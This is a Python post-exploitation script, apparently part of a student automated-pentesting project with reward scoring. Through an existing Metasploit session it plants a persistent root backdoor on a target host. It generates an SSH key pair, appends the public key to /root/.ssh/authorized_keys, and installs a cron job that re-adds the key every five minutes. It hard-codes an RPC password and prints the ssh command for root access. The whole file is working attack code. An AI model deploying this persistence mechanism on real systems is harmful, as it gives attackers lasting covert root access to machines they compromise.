#!/usr/bin/env python3
import subprocess
import json
import time
import os

KEY_PATH = "./id_rsa_pfe"

def generate_ssh_key_if_needed():
    if not os.path.exists(KEY_PATH):
        print(f"[PERSIST] 🔑 Génération d'une nouvelle paire de clés SSH...")
        try:
            subprocess.run(
                ["ssh-keygen", "-t", "rsa", "-b", "2048", "-N", "", "-f", KEY_PATH],
                check=True, capture_output=True
            )
            print(f"[PERSIST] ✅ Clés générées : {KEY_PATH} (privée) et {KEY_PATH}.pub (publique)")
        except Exception as e:
            print(f"[ERREUR] Impossible de générer les clés : {e}")
            return None

    with open(f"{KEY_PATH}.pub", "r") as f:
        return f.read().strip()

def exec_cmd_via_msf(session_id, cmd):
    try:
        from pymetasploit3.msfrpc import MsfRpcClient
        client = MsfRpcClient("varkas_pass", port=55553, ssl=False)
        sess   = client.sessions.session(session_id)
        sess.write(cmd + "\n")
        time.sleep(1.5)
        return True, sess.read()
    except Exception as e:
        return False, str(e)

def deploy_persistence(session_type="shell", session_id=None, target_ip=None):
    print(f"\n[PERSIST] Début de la phase de survie sur {target_ip}")

    ssh_pubkey = generate_ssh_key_if_needed()
    if not ssh_pubkey:
        return {"success": False, "error": "SSH Key generation failed"}

    cmd_ssh  = f"mkdir -p /root/.ssh && echo '{ssh_pubkey}' >> /root/.ssh/authorized_keys && chmod 700 /root/.ssh && chmod 600 /root/.ssh/authorized_keys"
    cron_cmd = f'(crontab -l 2>/dev/null; echo "*/5 * * * * echo {ssh_pubkey} >> /root/.ssh/authorized_keys") | crontab -'

    success = False
    if session_id:
        ok1, _ = exec_cmd_via_msf(session_id, cmd_ssh)
        ok2, _ = exec_cmd_via_msf(session_id, cron_cmd)
        success = ok1 and ok2

    result = {
        "success": success,
        "method": "SSH_AutoKey_Injection",
        "key_used": KEY_PATH,
        "reward": 150 if success else -50
    }

    if success:
        print(f"✅ Persistance établie sur {target_ip}")
        print(f"👉 Commande pour accès manuel : ssh -i {KEY_PATH} root@{target_ip}")

    return result

if __name__ == "__main__":
    key = generate_ssh_key_if_needed()
    if key: print("[OK] Clé prête.")
